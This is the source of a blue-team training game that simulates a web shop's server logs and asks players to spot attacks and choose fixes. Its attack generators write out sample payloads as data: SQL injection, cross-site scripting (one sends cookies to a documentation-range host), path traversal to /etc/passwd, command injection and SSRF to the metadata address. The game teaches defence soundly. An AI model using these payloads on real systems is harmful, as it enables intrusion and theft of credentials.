// CyberCompanion SOC Wall: the shift engine for the Blue Team "watch the traffic" challenge.
// DOM-free and fully seeded. Browser: window.SocWall. Node: module.exports (tests).
// Everything here is invented: the shop does not exist and 198.51.100.0/24 and 203.0.113.0/24 are documentation ranges.
(function () {
  'use strict';

  const COMPANY = 'Tidewater Outfitters';
  const HOST = 'shop.tidewater-outfitters.local';
  const SHIFT_MS = 300000; // a five minute shift
  const ATTACK_TYPES = ['sqli', 'xss', 'brute', 'path', 'cmdi', 'idor', 'ssrf'];

  // ---------- tuning (all times in simulated milliseconds) ----------
  const STEP_MS = 100;             // internal fixed time step
  const START_CLOCK_S = 9 * 3600 + 10 * 60; // the shift starts at 09:10:00
  const NORMAL_LINE_CHANCE = 0.45; // per step: about 4.5 normal requests per second
  const FIRST_ATTACK_MS = 15000;   // attacks start at 0:15 ...
  const LAST_ATTACK_MS = 270000;   // ... and the last one starts at 4:30
  const SPAWN_JITTER_MS = 6000;    // random wobble around evenly spaced slots (keeps at most 3 alerts live)
  const BURST_MS = 3000;           // an attack's lines arrive over about three seconds
  const ESCALATE_MS = 25000;       // severity goes up one level every 25 s
  const LIFETIME_MS = 70000;       // an unanswered alert is missed after 70 s
  const PROVE_POINTS = 25;         // proving the attack with its log line
  const CORRECT_POINTS = 100;      // the right fix
  const SPEED_MAX = 50;            // extra for a quick fix, fading to 0 over SPEED_WINDOW_MS after the alert
  const SPEED_WINDOW_MS = 60000;
  const STREAK_BONUS = 10;         // per clean fix in a row (first try), up to STREAK_CAP
  const STREAK_CAP = 5;
  const WRONG_PENALTY = 15;        // a wrong response
  const FALSE_ALARM_PENALTY = 10;  // pointing at an ordinary request
  const MISS_PENALTY = 40;         // an alert that was never dealt with
  const WRONG_ACCURACY_COST = 1 / 3; // each wrong response takes this much off that alert's accuracy credit
  const LINE_ACCURACY_COST = 0.1;  // each false alarm takes this much off that alert's accuracy credit
  const GRADES = [[0.9, 'A'], [0.75, 'B'], [0.55, 'C'], [0.35, 'D']]; // minimum accuracy; anything lower is F

  const SEVERITIES = ['low', 'medium', 'high'];

  // ---------- the response playbook ----------
  function opt(id, label, why, correct) { return { id, label, why, correct: !!correct }; }
  const BLOCK_IP = 'Block the visitor\'s IP address';
  const BLOCK_WHY = 'Attackers change address in seconds, and the weakness they used is still there for the next visitor.';
  const PLAYBOOK = {
    sqli: {
      title: 'Unusual requests to the product page', severity: 'medium',
      desc: 'The product page threw a run of database errors (500) for one visitor, then suddenly answered normally. Someone may be feeding it crafted input.',
      options: [
        opt('a', BLOCK_IP, BLOCK_WHY),
        opt('b', 'Rewrite the product lookup to use parameterised queries', 'Parameters keep user input as data, so injected text can never change the shape of the SQL query.', true),
        opt('c', 'Hide the database error messages', 'Hiding errors only makes the attack quieter. The injection still works.'),
        opt('d', 'Add a firewall rule that rejects requests containing quotes or SQL keywords', 'Filters miss encoded and reworded payloads, and the query is still built from user text. Fix the code, not just the doorway.')
      ]
    },
    xss: {
      title: 'Unusual requests to the search page', severity: 'low',
      desc: 'The search page rejected a batch of searches full of odd characters and HTML-like text, all from the same visitor.',
      options: [
        opt('a', 'Strip <script> tags from the search box before saving', 'Attackers use other tags and handlers such as <img onerror=...>, so removing one tag leaves the page running whatever it is given.'),
        opt('b', 'Encode user input when it is shown on the page', 'Encoding turns < and > into plain text, so the browser displays the script instead of running it.', true),
        opt('c', BLOCK_IP, BLOCK_WHY),
        opt('d', 'Tell customers not to click strange links', 'Awareness helps, but the flaw is in the page itself and the browser runs the script without any extra click.')
      ]
    },
    path: {
      title: 'Unusual requests to file downloads', severity: 'medium',
      desc: 'Someone is asking the download page for files outside the downloads folder. Most attempts were refused, but maybe not all.',
      options: [
        opt('a', 'Strip "../" out of the URL and carry on', 'Attackers use encoded and doubled forms like ..%2f and ....// that slip past a simple filter.'),
        opt('b', BLOCK_IP, BLOCK_WHY),
        opt('c', 'Make the downloads folder read-only and hide it from search engines', 'Read-only stops writing. This attacker is reading files, so nothing changes.'),
        opt('d', 'Serve only approved files, resolved inside the downloads folder', 'The server decides which files can leave. Whatever path the visitor types, it cannot climb out of the folder.', true)
      ]
    },
    cmdi: {
      title: 'Unusual requests to the network tools page', severity: 'high',
      desc: 'The network ping tool returned errors and timeouts for "hosts" that look nothing like an address.',
      options: [
        opt('a', 'Filter out the characters ; & and | from the host box, then run the command as before', 'Easy to get around, for example with newlines, backticks or $(...). The shell is still running attacker text.'),
        opt('b', 'Stop building shell commands from input; validate and call ping directly', 'With no shell involved, characters like ; and | are just text, so nothing extra can be run.', true),
        opt('c', BLOCK_IP, BLOCK_WHY),
        opt('d', 'Run the web server as an administrator', 'The opposite of what is needed. Commands injected into the server would run with even more power.')
      ]
    },
    ssrf: {
      title: 'Unusual requests to the page preview feature', severity: 'medium',
      desc: 'The page preview feature was asked to fetch internal addresses that nobody outside the company should be able to reach.',
      options: [
        opt('a', 'Fetch only from an approved list of sites, never internal addresses', 'The server can no longer be tricked into reaching places only it can see, such as the cloud metadata address.', true),
        opt('b', 'Block requests to 127.0.0.1 and 10.x addresses, and allow anything else', 'A blocklist always misses something: other internal ranges, IPv6, or a name that points inside. The metadata address 169.254.169.254 is not even on it.'),
        opt('c', BLOCK_IP, BLOCK_WHY),
        opt('d', 'Add a warning above the preview box', 'A warning is read by people. The attacker is sending requests straight to the server.')
      ]
    },
    brute: {
      title: 'Unusual activity on the login page', severity: 'low',
      desc: 'The login page saw a long run of failed logins from one address within a few seconds.',
      options: [
        opt('a', 'Relax the password rules so people remember them', 'Weaker passwords make guessing easier, which is the opposite of what is needed.'),
        opt('b', BLOCK_IP, 'Helps for a moment, but they come back from another address. The account that was guessed is still at risk.'),
        opt('c', 'Lock every account permanently after three failed attempts, until staff unlock it', 'Anyone can now lock out real customers on purpose, and a patient attacker just guesses slowly. Throttle instead.'),
        opt('d', 'Reset that account\'s password, then add rate limiting and MFA', 'The guessed password is retired, and slowing repeated tries plus a second factor stops this from working again.', true)
      ]
    },
    idor: {
      title: 'Unusual activity on the orders API', severity: 'low',
      desc: 'One visitor asked the orders API for many different order numbers in a row, and most were refused.',
      options: [
        opt('a', BLOCK_IP, BLOCK_WHY),
        opt('b', 'Use longer order numbers and nothing else', 'Harder to guess helps a little, but anyone who learns a number can still read that order.'),
        opt('c', 'Log the customer out', 'They just log in again. The API still hands over any order it is asked for.'),
        opt('d', 'Check on the server that each order belongs to the logged-in customer', 'The server verifies ownership on every request, so changing the number in the URL gets a refusal.', true)
      ]
    }
  };

  // ---------- seeded randomness ----------
  function makeRng(seed) {
    let st = (Math.imul((seed | 0) ^ 0x9e3779b9, 2654435761) + 12345) >>> 0;
    const api = {
      next() { st = (Math.imul(st, 1664525) + 1013904223) >>> 0; return st / 4294967296; },
      int(n) { return Math.floor(api.next() * n); },
      pick(a) { return a[api.int(a.length)]; },
      get state() { return st; },
      set state(v) { st = v >>> 0; }
    };
    for (let i = 0; i < 8; i++) api.next();
    return api;
  }

  // ---------- ordinary traffic ----------
  // [method, path, status, weight]. Includes harmless oddities so not every 404 or 401 is an attack.
  const NORMAL = [
    ['GET', '/', 200, 10], ['GET', '/products', 200, 9], ['GET', '/products?page=2', 200, 4],
    ['GET', '/products/48', 200, 5], ['GET', '/products/112', 200, 5], ['GET', '/cart', 200, 4],
    ['GET', '/static/app.js', 200, 6], ['GET', '/static/style.css', 200, 6], ['GET', '/static/logo.png', 200, 5],
    ['GET', '/search?q=running+shoes', 200, 4], ['GET', '/search?q=O%27Brien+hat', 200, 1],
    ['GET', '/search?q=tom+%26+jerry+mug', 200, 1], ['GET', '/search?q=2+%3C+3', 200, 1],
    ['GET', '/download?file=size-guide.pdf', 200, 2], ['GET', '/api/products?limit=20', 200, 3],
    ['POST', '/login', 200, 3], ['POST', '/login', 401, 2], ['POST', '/cart/add', 200, 3],
    ['GET', '/api/cart', 401, 2], ['GET', '/favicon.ico', 404, 3], ['GET', '/old-sale', 404, 2],
    ['GET', '/robots.txt', 200, 1], ['GET', '/health', 200, 1], ['HEAD', '/', 200, 1],
    ['GET', '/account', 302, 2], ['GET', '/wp-login.php', 404, 1]
  ];
  const NORMAL_TOTAL = NORMAL.reduce((n, r) => n + r[3], 0);

  function makeVisitors(rng) {
    const out = [];
    for (let i = 0; i < 36; i++) out.push('10.' + (rng.int(4) + 1) + '.' + (rng.int(250) + 1) + '.' + (rng.int(250) + 2));
    return out;
  }

  // ---------- attack bursts ----------
  // Each builder returns lines in arrival order: { method, path, status, proof }. Exactly one has proof: true.
  function ln(method, path, status, proof) { return { method, path, status, proof: !!proof }; }

  const BURSTS = {
    sqli(rng) {
      const out = [ln('GET', '/products?id=1%27', 500), ln('GET', '/products?id=1%27%20OR%20%271%27%3D%271', 500)];
      const cols = 3 + rng.int(3); // wrong column counts make the database error out
      for (let i = 1; i <= cols; i++) out.push(ln('GET', '/products?id=-1%20UNION%20SELECT%20' + new Array(i).fill('NULL').join(',') + '--', 500));
      out.push(ln('GET', '/products?id=-1%20UNION%20SELECT%20username,password%20FROM%20users--', 200, true));
      return out;
    },
    xss(rng) {
      const out = [
        ln('GET', '/search?q=%3Cscript%3Ealert(1)%3C/script%3E', 400),
        ln('GET', '/search?q=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E', 400),
        ln('GET', '/search?q=%22%3E%3Csvg%20onload%3Dalert(1)%3E', 400),
        ln('GET', '/search?q=%3Cbody%20onload%3Dalert(1)%3E', 400),
        ln('GET', '/search?q=%3Ciframe%20src%3Djavascript:alert(1)%3E', 400),
        ln('GET', '/search?q=%3Cscript%3Eprompt(1)%3C/script%3E', 400),
        ln('GET', '/search?q=%3Cdetails%20open%20ontoggle%3Dalert(1)%3E', 400),
        ln('GET', '/search?q=%3Cscript%3Enew%20Image().src%3D%27http://203.0.113.' + (10 + rng.int(200)) + '/c%3F%27%2Bdocument.cookie%3C/script%3E', 200, true)
      ];
      return out;
    },
    path() {
      return [
        ln('GET', '/download?file=..%2Fconfig.php', 400),
        ln('GET', '/download?file=....//....//etc/passwd', 400),
        ln('GET', '/download?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd', 400),
        ln('GET', '/download?file=../etc/passwd', 404),
        ln('GET', '/download?file=../../etc/passwd', 404),
        ln('GET', '/download?file=../../../etc/passwd', 200, true),
        ln('GET', '/download?file=../../../etc/shadow', 403),
        ln('GET', '/download?file=../../../var/www/app/.env', 404),
        ln('GET', '/download?file=../../../etc/hosts', 403)
      ];
    },
    cmdi() {
      return [
        ln('GET', '/tools/ping?host=127.0.0.1;id', 400),
        ln('GET', '/tools/ping?host=127.0.0.1%26%26whoami', 400),
        ln('GET', '/tools/ping?host=127.0.0.1%7Cuname%20-a', 500),
        ln('GET', '/tools/ping?host=127.0.0.1;ls%20-la', 500),
        ln('GET', '/tools/ping?host=%60id%60', 500),
        ln('GET', '/tools/ping?host=127.0.0.1;sleep%205', 504),
        ln('GET', '/tools/ping?host=127.0.0.1;cat%20/etc/passwd', 200, true),
        ln('GET', '/tools/ping?host=127.0.0.1;ls%20/var/www', 500)
      ];
    },
    ssrf() {
      return [
        ln('GET', '/preview?url=http://localhost/admin', 403),
        ln('GET', '/preview?url=http://127.0.0.1:8080/', 502),
        ln('GET', '/preview?url=http://10.0.0.5/', 504),
        ln('GET', '/preview?url=http://192.168.0.1/', 504),
        ln('GET', '/preview?url=http://10.0.0.8:3306/', 502),
        ln('GET', '/preview?url=file:///etc/hosts', 400),
        ln('GET', '/preview?url=http://localhost:6379/', 502),
        ln('GET', '/preview?url=http://169.254.169.254/latest/meta-data/', 200, true),
        ln('GET', '/preview?url=http://[::1]/', 504)
      ];
    },
    brute(rng) {
      const out = [];
      const fails = 8 + rng.int(3);
      for (let i = 0; i < fails; i++) out.push(ln('POST', '/login', 401));
      out.push(ln('POST', '/login', 200, true));
      return out;
    },
    idor(rng) {
      const out = [];
      const start = 3000 + rng.int(5000);
      const n = 10 + rng.int(3);
      for (let i = 0; i < n; i++) out.push(ln('GET', '/api/orders/' + (start + i), i === n - 1 ? 200 : (i % 3 === 2 ? 404 : 403), i === n - 1));
      return out;
    }
  };

  // ---------- helpers ----------
  function p2(n) { return (n < 10 ? '0' : '') + n; }
  function clock(t) {
    const s = Math.floor(t / 1000) + START_CLOCK_S;
    return p2(Math.floor(s / 3600) % 24) + ':' + p2(Math.floor(s / 60) % 60) + ':' + p2(s % 60);
  }
  function formatLine(line) {
    return clock(line.t) + ' ' + line.ip + ' ' + line.method + ' ' + line.path + ' ' + line.status;
  }
  function isLive(a) { return a.status === 'open' || a.status === 'proved'; }

  function shuffle(rng, arr) {
    const a = arr.slice();
    for (let i = a.length - 1; i > 0; i--) {
      const j = rng.int(i + 1);
      const tmp = a[i]; a[i] = a[j]; a[j] = tmp;
    }
    return a;
  }

  function createShift(seed) {
    const rng = makeRng(seed);
    // Seven attack types always appear; one or two repeat. Spawn slots are evenly spaced with a little wobble,
    // which keeps any four consecutive attacks further apart than LIFETIME_MS (so at most three are live).
    const types = ATTACK_TYPES.slice();
    const extra = 7 + rng.int(3);
    while (types.length < extra) types.push(rng.pick(ATTACK_TYPES));
    const order = shuffle(rng, types);
    const gap = (LAST_ATTACK_MS - FIRST_ATTACK_MS) / (order.length - 1);
    const plan = order.map((type, i) => {
      const wobble = rng.int(2 * SPAWN_JITTER_MS + 1) - SPAWN_JITTER_MS;
      const raw = Math.min(LAST_ATTACK_MS, Math.max(FIRST_ATTACK_MS, FIRST_ATTACK_MS + i * gap + wobble));
      return { type, at: Math.round(raw / STEP_MS) * STEP_MS };
    });
    return {
      seed, elapsed: 0, ended: false, score: 0, streak: 0, lines: [], alerts: [],
      stats: { proofs: 0, falseAlarms: 0, wrongAnswers: 0, resolved: 0, missed: 0 },
      _rng: rng, _visitors: makeVisitors(rng), _plan: plan, _next: 0, _pending: [],
      _nextLine: 1, _lineById: {}, _acc: 0
    };
  }

  function emit(shift, line, alert, events) {
    shift.lines.push(line);
    shift._lineById[line.id] = line;
    if (alert) alert.lineIds.push(line.id);
    events.push({ type: 'line', id: line.id });
  }

  function spawnAlert(shift, entry, events) {
    const rng = shift._rng;
    const lines = BURSTS[entry.type](rng);
    const ip = rng.pick(['198.51.100', '203.0.113']) + '.' + (rng.int(200) + 20);
    const optionIds = shuffle(rng, PLAYBOOK[entry.type].options.map((o) => o.id));
    const alert = {
      id: 'A' + (shift.alerts.length + 1), type: entry.type, severity: PLAYBOOK[entry.type].severity,
      status: 'open', spawnedAt: entry.at, lineIds: [], proofLineId: null, answeredAt: null, wrongTries: 0, lineMistakes: 0, optionIds
    };
    const gap = BURST_MS / lines.length;
    lines.forEach((spec, i) => {
      const line = {
        id: 'L' + (shift._nextLine++), t: entry.at + Math.round((i * gap) / STEP_MS) * STEP_MS, ip,
        method: spec.method, path: spec.path, status: spec.status, alertId: alert.id, proof: spec.proof
      };
      if (spec.proof) alert.proofLineId = line.id;
      shift._pending.push({ line, alert });
    });
    shift.alerts.push(alert);
    events.push({ type: 'alert', id: alert.id });
  }

  function normalLine(shift) {
    const rng = shift._rng;
    let r = rng.next() * NORMAL_TOTAL;
    let row = NORMAL[0];
    for (let i = 0; i < NORMAL.length; i++) { r -= NORMAL[i][3]; if (r < 0) { row = NORMAL[i]; break; } }
    return {
      id: 'L' + (shift._nextLine++), t: shift.elapsed, ip: rng.pick(shift._visitors),
      method: row[0], path: row[1], status: row[2], alertId: null, proof: false
    };
  }

  function miss(shift, alert, events) {
    alert.status = 'missed';
    shift.score -= MISS_PENALTY;
    shift.streak = 0;
    shift.stats.missed++;
    events.push({ type: 'missed', id: alert.id });
  }

  function step(shift, events) {
    shift.elapsed += STEP_MS;
    const now = shift.elapsed;

    while (shift._next < shift._plan.length && shift._plan[shift._next].at <= now) {
      spawnAlert(shift, shift._plan[shift._next++], events);
    }
    if (shift._pending.length) {
      const still = [];
      shift._pending.forEach((p) => { if (p.line.t <= now) emit(shift, p.line, p.alert, events); else still.push(p); });
      shift._pending = still;
    }
    if (shift._rng.next() < NORMAL_LINE_CHANCE) emit(shift, normalLine(shift), null, events);

    shift.alerts.forEach((a) => {
      if (!isLive(a)) return;
      const age = now - a.spawnedAt;
      if (age >= LIFETIME_MS) { miss(shift, a, events); return; }
      const want = Math.min(SEVERITIES.length - 1, SEVERITIES.indexOf(PLAYBOOK[a.type].severity) + Math.floor(age / ESCALATE_MS));
      if (want > SEVERITIES.indexOf(a.severity)) {
        a.severity = SEVERITIES[want];
        events.push({ type: 'escalate', id: a.id });
      }
    });

    if (now >= SHIFT_MS) {
      shift.alerts.forEach((a) => { if (isLive(a)) miss(shift, a, events); });
      shift.ended = true;
      events.push({ type: 'end', id: 'shift' });
    }
  }

  function tick(shift, dtMs) {
    const events = [];
    if (shift.ended || !(dtMs > 0)) return events;
    shift._acc += dtMs;
    while (shift._acc >= STEP_MS && !shift.ended) {
      shift._acc -= STEP_MS;
      step(shift, events);
    }
    return events;
  }

  function findAlert(shift, id) {
    for (let i = 0; i < shift.alerts.length; i++) if (shift.alerts[i].id === id) return shift.alerts[i];
    return null;
  }

  // Clicking a log line as proof of an alert.
  function proveLine(shift, alertId, lineId) {
    const alert = findAlert(shift, alertId);
    if (shift.ended || !alert || !isLive(alert)) return { kind: 'closed', delta: 0 };
    const line = shift._lineById[lineId];
    if (!line || (line.alertId && line.alertId !== alert.id)) return { kind: 'wrong-alert', delta: 0 };
    if (!line.alertId) {
      shift.score -= FALSE_ALARM_PENALTY;
      shift.streak = 0;
      shift.stats.falseAlarms++;
      alert.lineMistakes++;
      return { kind: 'false-alarm', delta: -FALSE_ALARM_PENALTY };
    }
    // any request from this attack proves it; the summary still shows the one that succeeded
    if (alert.status === 'proved') return { kind: 'already', delta: 0 };
    alert.status = 'proved';
    shift.score += PROVE_POINTS;
    shift.stats.proofs++;
    return { kind: 'proved', delta: PROVE_POINTS };
  }

  // Choosing a response for a proved alert.
  function respond(shift, alertId, optionId) {
    const alert = findAlert(shift, alertId);
    if (shift.ended || !alert || !isLive(alert)) return { kind: 'closed', why: '', delta: 0 };
    if (alert.status === 'open') return { kind: 'not-proved', why: '', delta: 0 };
    const option = PLAYBOOK[alert.type].options.find((o) => o.id === optionId);
    if (!option) return { kind: 'unknown', why: '', delta: 0 };
    if (!option.correct) {
      alert.wrongTries++;
      shift.score -= WRONG_PENALTY;
      shift.streak = 0;
      shift.stats.wrongAnswers++;
      return { kind: 'wrong', why: option.why, delta: -WRONG_PENALTY };
    }
    const age = shift.elapsed - alert.spawnedAt;
    const speed = Math.round(SPEED_MAX * Math.max(0, 1 - age / SPEED_WINDOW_MS));
    const clean = alert.wrongTries === 0;
    const bonus = clean ? Math.min(shift.streak, STREAK_CAP) * STREAK_BONUS : 0;
    const delta = CORRECT_POINTS + speed + bonus;
    alert.status = 'resolved';
    alert.answeredAt = shift.elapsed;
    shift.score += delta;
    shift.streak = clean ? shift.streak + 1 : 0;
    shift.stats.resolved++;
    return { kind: 'correct', why: option.why, delta };
  }

  function summary(shift) {
    const total = shift.alerts.length;
    let credit = 0; let rightFixes = 0; let respMs = 0;
    const items = shift.alerts.map((a) => {
      const resolved = a.status === 'resolved';
      if (resolved) {
        rightFixes++;
        respMs += a.answeredAt - a.spawnedAt;
        credit += Math.max(0, 1 - WRONG_ACCURACY_COST * a.wrongTries - LINE_ACCURACY_COST * a.lineMistakes);
      }
      const proof = shift._lineById[a.proofLineId];
      return {
        alertId: a.id, type: a.type, outcome: resolved ? 'resolved' : 'missed', wrongTries: a.wrongTries,
        fix: PLAYBOOK[a.type].options.find((o) => o.correct).label, proofLine: proof ? formatLine(proof) : ''
      };
    });
    const accuracy = total ? credit / total : 0;
    let grade = 'F';
    for (let i = 0; i < GRADES.length; i++) if (accuracy >= GRADES[i][0]) { grade = GRADES[i][1]; break; }
    return { score: shift.score, grade, accuracy, avgResponseMs: rightFixes ? Math.round(respMs / rightFixes) : 0, rightFixes, total, items };
  }

  // Requests per second over the last `buckets` whole seconds (oldest first).
  function trafficSeries(shift, buckets) {
    const out = new Array(buckets).fill(0);
    if (shift.elapsed <= 0) return out;
    const last = Math.floor(shift.elapsed / 1000) - 1; // leave out the partial second so the right edge is not dragged down
    for (let i = shift.lines.length - 1; i >= 0; i--) {
      const idx = buckets - 1 - (last - Math.floor(shift.lines[i].t / 1000));
      if (idx < 0) { if (shift.lines[i].t < (last - buckets + 1) * 1000) break; continue; }
      if (idx < buckets) out[idx]++;
    }
    return out;
  }

  const SocWall = {
    COMPANY, HOST, SHIFT_MS, LIFETIME_MS, MISS_PENALTY, ATTACK_TYPES, PLAYBOOK,
    createShift, tick, proveLine, respond, summary, formatLine, trafficSeries
  };

  if (typeof window !== 'undefined') window.SocWall = SocWall;
  if (typeof module !== 'undefined' && module.exports) module.exports = SocWall;
})();
